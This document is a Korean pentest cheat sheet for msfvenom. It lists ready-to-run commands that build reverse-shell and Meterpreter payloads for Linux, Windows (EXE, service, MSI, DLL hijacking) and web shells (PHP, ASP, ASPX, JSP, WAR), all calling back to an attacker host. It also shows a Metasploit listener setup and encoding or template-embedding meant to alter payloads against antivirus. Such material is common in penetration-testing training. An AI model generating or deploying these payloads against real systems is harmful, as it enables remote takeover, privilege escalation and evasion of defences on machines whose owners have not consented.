# Msfvenom

# 리버스쉘 — msfvenom 페이로드 생성

---

## 페이로드 선택

```bash
# 사용 가능한 페이로드 확인
msfvenom -l payloads
```

- `-p`: 페이로드 선택
- `LHOST` / `LPORT`: 대상이 다시 연결할 주소와 포트
- `-f`: 출력 파일 형식
- `windows/x64/meterpreter/reverse_tcp`: staged. 작은 stager가 연결한 뒤 나머지 stage를 받음
- `windows/x64/meterpreter_reverse_tcp`: stageless. 실행에 필요한 내용을 함께 전달
- 파일 생성만으로 셸이 열리지는 않음. 생성한 파일이 대상에서 실행되어야 함
  
---

## Linux

```bash
# ELF (x86)
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f elf > shell.elf

# ELF (x64)
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f elf > shell64.elf

# 실행
chmod +x shell.elf
./shell.elf
```

---

## Windows

```bash
# EXE (x86)
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f exe > shell32.exe

# EXE (x64)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f exe > shell64.exe

# 서비스 바이너리 형태 (권한상승용)
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f exe-service > service.exe

# MSI (AlwaysInstallElevated)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f msi > evil.msi

# DLL (DLL Hijacking)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f dll > evil.dll
```

---

## 웹쉘

```bash
# PHP
msfvenom -p php/reverse_php LHOST=<칼리IP> LPORT=4444 -f raw > shell.php

# ASP
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f asp > shell.asp

# ASPX
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f aspx > shell.aspx
### 트러블 슈팅
# msfvenom이 No arch selected, selecting arch: x86을 출력했다면 오류가 아니라 32비트 페이로드를 선택했다는 뜻이다
# 만약 x86 페이로드로 리버스 셸이 연결이 안될 경우 x64로 시도해 볼 수 있다
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f aspx > shell64.aspx


# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f raw > shell.jsp

# WAR (Tomcat)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f war > shell.war
```

---

## Meterpreter (기능 확장)

```bash
# Linux
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f elf > meter.elf

# Windows
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<칼리IP> LPORT=4444 -f exe > meter.exe
```

---

## 리스너 (Metasploit)

```bash
msfconsole -q
use exploit/multi/handler   # Metasploit에서 리버스 셸 연결을 받아 줄 모듈
set payload <생성한 핸들러의 페이로드>    # ex) windows/shell_reverse_tcp
set LHOST <칼리IP>
set LPORT 4444
exploit -j    # 백그라운드 실행
sessions -i <셸 넘버> # 생성된 셸 세션으로 들어가기 
```

---

## 인코딩

```bash
# shikata_ga_nai 인코더
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -f exe > encoded.exe

# 템플릿 바이너리에 삽입
msfvenom -p windows/shell_reverse_tcp LHOST=<칼리IP> LPORT=4444 \
  -x /usr/share/windows-binaries/plink.exe -f exe > payload.exe
```

인코딩은 페이로드의 표현을 바꾸는 기능이며, AV 탐지 회피를 보장하지 않는다.
